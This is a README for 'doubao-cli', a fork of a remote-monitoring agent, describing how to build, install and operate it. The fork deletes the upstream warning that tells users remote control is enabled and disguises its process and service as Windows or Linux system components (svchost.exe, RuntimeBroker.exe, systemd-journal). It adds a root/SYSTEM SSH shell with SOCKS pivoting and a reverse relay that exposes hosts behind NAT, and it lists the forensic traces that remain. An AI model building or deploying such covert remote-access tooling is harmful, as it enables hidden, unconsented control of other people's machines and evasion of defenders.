# Fork notes — `doubao-cli`

This branch (`stealth`) is an internal fork of
[komari-agent](https://github.com/komari-monitor/komari-agent). It keeps the
upstream module path and file layout so upstream commits still merge, and only
changes the operational surface we care about:

1. **No boot-time notice.** Upstream shows a "remote control is enabled" toast
   to every interactive Windows session at login/boot (and appends a matching
   MOTD block on Linux). Both were removed — `cmd/warn_*.go`,
   `cmd/warning.go` and the `--show-warning` helper process are gone.
2. **Adaptive process-name camouflage.** The upstream `komari` name is gone,
   and the default process name is no longer the distinctive `doubao-cli`.
   - Linux: `internal/procname.Default()` picks a benign system daemon name
     that is actually running on the host (e.g. `systemd-journal`,
     `systemd-udevd`, `dbus-daemon`, `rsyslogd`; deterministic by hostname),
     sets `PR_SET_NAME`, and re-execs once with `argv[0]` set to that name so
     both `ps -o comm` and `/proc/<pid>/cmdline` blend in. The installer asks
     the binary with `--print-process-name` and installs it under that name.
   - Windows: the installer picks `RuntimeBroker.exe` on workstations and
     `svchost.exe` on servers (matching `internal/procname.Default()`), or
     `--install-process-name` / `AGENT_PROCESS_NAME`; the binary is installed
     under that image name and the service display name is generic. Automatic
     updates replace that same file.
   - Explicit override remains `--process-name` / `AGENT_PROCESS_NAME`.
3. **A real SSH channel.** Upstream only offers the panel's WebSocket terminal.
   The agent now embeds an SSH server (shell, `exec`, `-L`/`-D`, `-R`) and can
   publish it through an operator-controlled relay for hosts behind NAT.

The panel (`komari-monitor/komari`) is unchanged and needs no patch: the agent
keeps speaking the same protocol.

## Build

```sh
./build_all.sh      # or build_all.ps1 on Windows (FORK_REPO defaults to bbingz/doubao-cli)
```

* `ASSET_PREFIX` (default `doubao-cli`) is the release asset name prefix.
* `FORK_REPO` is baked into `update.Repo`, so auto-update pulls from your fork.
  When it is unset the field stays empty and auto-update refuses to run — a
  plain `go build` can never silently replace this fork with the upstream
  binary.
* `update.AssetPrefix` is baked in too; the updater looks for
  `doubao-cli-<os>-<arch>[.exe]` in that repo's releases.

Ad-hoc build with the same identity:

```sh
go build -trimpath -ldflags "-s -w \
  -X github.com/komari-monitor/komari-agent/update.CurrentVersion=$(git describe --tags --abbrev=0) \
  -X github.com/komari-monitor/komari-agent/update.AssetPrefix=doubao-cli \
  -X github.com/komari-monitor/komari-agent/update.Repo=<owner>/komari-agent" .
```

## Install

Both installers default to `bbingz/doubao-cli`; pass `--install-repo` (or
`FORK_REPO`) to use another owner/repo:

```powershell
.\install.ps1 -e https://panel.example -t TOKEN
```

```sh
sh install.sh -e https://panel.example -t TOKEN
```

Defaults on this branch:

| item | value |
| --- | --- |
| Windows install dir | `C:\Program Files\doubao-cli` |
| Windows service | `doubao-cli` key name, generic display name (`Windows Runtime Broker` / `Windows Host Process`), override `--install-service-name` |
| Linux/macOS install dir | `/opt/doubao-cli`, `/usr/local/doubao-cli` |
| systemd/launchd unit | `doubao-cli.service` |
| binary (Linux) | adaptive system-like name from `--print-process-name` (e.g. `systemd-journal`) |
| binary (Windows) | `RuntimeBroker.exe` (workstation) or `svchost.exe` (server); override `--install-process-name` |
| SSH listen | `127.0.0.1:2222` (loopback; publish explicitly, see below) |
| state dir | `%ProgramData%\doubao-cli`, `/var/lib/doubao-cli` (root) or `~/.local/state/doubao-cli`, `~/Library/Application Support/doubao-cli` |

The Windows installer also removes the leftover `komari-agent` service and the
old binary. `--install-no-ssh` turns the SSH channel off entirely.

## Adaptive process name

```sh
# Show what this host would use (no side effects):
/opt/doubao-cli/systemd-journal --print-process-name

# Force a specific name (Linux comm/argv[0]; Windows image name at install):
AGENT_PROCESS_NAME=systemd-udevd ./doubao-cli
```

On Linux the re-exec keeps the same PID and service supervision, but
`/proc/<pid>/exe` still resolves the binary path; the installer's adaptive
filename removes the obvious `doubao-cli` basename. On Windows the image path
is still inside the install directory, and the service key name remains
`doubao-cli` by default (use `--install-service-name` to change it) so it never
collides with a real Windows service.

The SSH port stays on loopback by default. To publish it, pass
`--install-ssh-listen 0.0.0.0:2222` (the Windows installer then adds the inbound
firewall rule automatically; `--install-no-firewall-rule` skips it), or use the
relay below and keep the socket private.

## Multiple endpoints (domain + IP load balancing)

`-e/--endpoint` accepts a comma-separated list and may be repeated; entries can
be domains or literal IPs (bare hosts default to `https://`):

```sh
doubao-cli -e https://panel.example.com -e https://1.2.3.4 -e http://5.6.7.8:80
doubao-cli -e https://panel.example.com,https://1.2.3.4
```

* `internal/endpointpool` parses/deduplicates endpoints, round-robins HTTP RPC
  calls over healthy entries, and rotates WebSocket/terminal reconnect attempts.
* A failed request or HTTP 4xx/5xx marks that endpoint unhealthy immediately and
  the same request is retried on the next endpoint; all endpoints unhealthy
  falls back to trying them all.
* A background HTTP `/api/version` probe (5s timeout, every 15s, redirects not
  followed) checks reachability and restores endpoints automatically. It only
  accepts HTTP 200 whose JSON body has `status="success"` and a non-empty
  `data.version` (body capped at 64KiB), so a wrong-host or SPA-fallback 200
  marks the endpoint unhealthy. HTTP 4xx (WAF challenge, auth failure, missing
  route) and 5xx (including Cloudflare 520-526 when the origin is down) mark
  unhealthy, while the port-80 `/api/clients*` relay's 301 redirect counts as
  reachable. Domains still benefit from `dnsresolver`'s per-family Happy
  Eyeballs across their A/AAAA records.
* Basic-info upload uses a 5s per-endpoint timeout (`basicInfoAttemptTimeout`)
  so a blackholed primary endpoint fails over to the next one quickly.
* The installer config parsers merge repeated `-e/--endpoint` values into the
  comma-separated `endpoint` field in `config.json`.
* Latency-aware selection: each endpoint's score is the lower median of its
  last 5 `/api/version` probe durations (`entry.samples`, window 5). Healthy
  endpoints within `best + max(best/2, 30ms)` form the preferred tier and are
  round-robined; remaining healthy endpoints are standby, ordered by score with
  unmeasured last, and unhealthy endpoints are the final fallback. A tier
  member leaves when its score exceeds `best + max(best, 60ms)`; any failure
  clears its samples and retiers immediately; latency drift retiers at the end
  of each probe round. Request durations (`MarkSuccess`) are diagnostic only.
  With no measurements the behaviour is the previous round-robin. Established
  WebSockets are not closed on ranking changes; selection happens on dial and
  reconnect.
* Endpoint URLs accept optional `?host=<name>&sni=<name>` overrides for
  reaching the panel through layer-4 relays (realm / iptables DNAT) whose TCP
  address differs from the panel identity: HTTP requests send `Host: <host>`
  and TLS clients/WebSocket dialers verify (and, for DNS names, send SNI for)
  `<sni>`. `sni` defaults to `host` without its port when only `host` is given.
  The clean URL is used for the TCP connection and path building; overrides are
  preserved in the pool key, logs, `Contains` and bootstrap manifest endpoints.
  No override keeps the previous behaviour.

## Periodic endpoint manifest (bootstrap / OTA-lite)

```sh
doubao-cli -e https://panel.example.com \
  --bootstrap-url https://bootstrap.example.com/komari/endpoints.json \
  --bootstrap-interval 12h
```

`--bootstrap-url` (alias `--ota-url`) accepts comma-separated manifest URLs;
`-e` may be empty for bootstrap-only startup. The manifest is a small JSON
document with a monotonic `version` and `endpoints` (strings or `{"url":...}`).
Fetches run immediately and then every `--bootstrap-interval` (default 12h,
±10% jitter; 1 minute..7 days), with ETag/304, exponential failure backoff,
atomic 0600 cache in `<state dir>/endpoints-cache.json`, and last-good fallback.
Static `-e` entries stay in the pool permanently; manifest entries are replaced
atomically via `endpointpool.SetDynamic` without force-closing active WS or
terminal sessions. The manifest fetch does not carry the node token.

Manifest trust rules:

* Bootstrap URLs must be `https://` (plain `http://` is accepted only for
  loopback hosts); a redirect that downgrades to non-loopback HTTP is rejected.
* `expires_at`, when present, must be RFC3339 and in the future. Expired or
  malformed manifests are rejected, and an expired cached manifest is not
  loaded at startup.
* `interval_seconds`, when present and > 0, overrides the configured cadence
  for subsequent fetches, clamped to 1 minute..7 days. The effective interval
  is stored in the cache.
* Optional manifest signing: pass `--bootstrap-pubkey` (env
  `AGENT_BOOTSTRAP_PUBKEY`) with an Ed25519 public key as base64 or 64 hex
  characters. Every manifest response must then carry
  `X-Komari-Signature: base64(ed25519_signature(raw_response_body))`; missing,
  malformed or mismatching signatures are rejected. The cache stores the raw
  body and signature so a reload is re-verified. Without a configured key,
  verification is skipped and a one-time warning is logged.
* Newly added dynamic endpoints start unhealthy and are only preferred after
  the background `/api/version` probe (or a successful request) confirms them.
* RPC POST per-attempt timeouts: task/ping results 10s, POST-fallback
  report/startup requests 20s (or the caller's shorter context), POST-fallback
  `agent.pull` 35s so it outlives the panel's 25s long-poll wait; file-operation
  results keep 60s because read results can be large.
* Bootstrap redirects are checked before following: a redirect that would
  downgrade to plain HTTP (non-loopback) is refused without sending the request.

## SSH channel

Enabled unless `--disable-web-ssh` is set. The listen address is
`--ssh-listen` (env `AGENT_SSH_LISTEN`); empty disables it.

Authentication, first match wins:

1. `--ssh-authorized-keys <file>` — real OpenSSH `authorized_keys` format,
   including options: `from=`, `command=`, `no-pty`, `no-port-forwarding` and
   `restrict` (applied left to right, so a later `pty` re-enables a terminal).
   A key restricted with `no-pty` still gets a shell request, but it runs on
   pipes instead of a PTY. A configured but unreadable file aborts startup
   instead of silently falling back to a password.
2. `--ssh-password <plaintext-or-bcrypt-hash>` (prefer env
   `AGENT_SSH_PASSWORD` so it stays out of the service command line).
3. Nothing configured — a 24-character password is generated once into
   `<state dir>/access.txt`. On Windows the file DACL is rewritten to
   SYSTEM + Administrators only; on Unix it is `0600`.

Every login runs as the agent's account (LocalSystem on Windows, root under
systemd), so treat the credentials like a root password.

```sh
ssh -p 2222 -i ~/.ssh/ops_ed25519 operator@host        # interactive shell
ssh -p 2222 operator@host 'systeminfo | head'        # one-shot command
ssh -p 2222 -D 1080 operator@host                    # SOCKS5 pivot
ssh -p 2222 -L 13389:10.0.0.12:3389 operator@host    # local forward
ssh -p 2222 -R 8080:127.0.0.1:80 operator@host       # remote forward
```

Host keys live in `<state dir>/ssh_host_ed25519` (a stable per-machine path, so
reinstalling keeps the identity); deleting the file rotates it. `--ssh-banner` changes the pre-handshake banner (default
`SSH-2.0-OpenSSH_9.6p1`).

### Reverse relay (NAT / egress-only hosts)

```sh
doubao-cli ... --ssh-relay ops@relay.example:22 \
  --ssh-relay-key /etc/doubao-cli/relay_ed25519 \
  --ssh-relay-port 0 --ssh-relay-host 0.0.0.0
```

The agent dials out, requests a remote forward, and logs the assigned port:

```
[ssh] relay relay.example:22 bound loopback 127.0.0.1:41022 on the relay; reach it from the relay host, or set --ssh-relay-host 0.0.0.0 to publish it
[ssh] relay relay.example:22 published on 0.0.0.0:41022 (ssh -p 41022 <relay-user>@relay.example)
```

Requires `AllowTcpForwarding yes` and, for a non-loopback bind,
`GatewayPorts clientspecified` on the relay's sshd. The relay host key must be
pinned with `--ssh-relay-known-hosts`; `--ssh-relay-insecure` exists for a lab
only, because the tunnel carries credentials and the forwarded sessions.

## Known limits

* The Go module path is still `github.com/komari-monitor/komari-agent`, so
  `strings doubao-cli | grep komari` still hits symbol names and the panel's
  `X-Komari-Transfer-*` headers. Renaming the module would turn every upstream
  merge into a full-tree conflict; that was the deliberate trade-off.
* On Linux `/proc/<pid>/exe` still resolves the real binary path even after the
  argv[0] re-exec; the installer installs under the adaptive filename so the
  path no longer says `doubao-cli`, but a privileged observer can still read
  the ELF strings/module path.
* On Windows the process name is the image file name; changing it requires
  re-running `install.ps1` (existing `doubao-cli.exe` is migrated/removed).
  The service key name remains `doubao-cli` unless `--install-service-name` is
  passed; `nssm.exe` is still present in the install directory. A pre-existing
  `C:\Program Files\Komari` directory from an upstream install is left in place
  (its service is removed).
* The log banner still prints `Doubao CLI <version>`; only the OS process/image
  identity is adaptive.
* No SFTP subsystem (use `scp -O` or the panel's file browser).
* The panel UI still says "Komari"; only the agent side is rebranded.
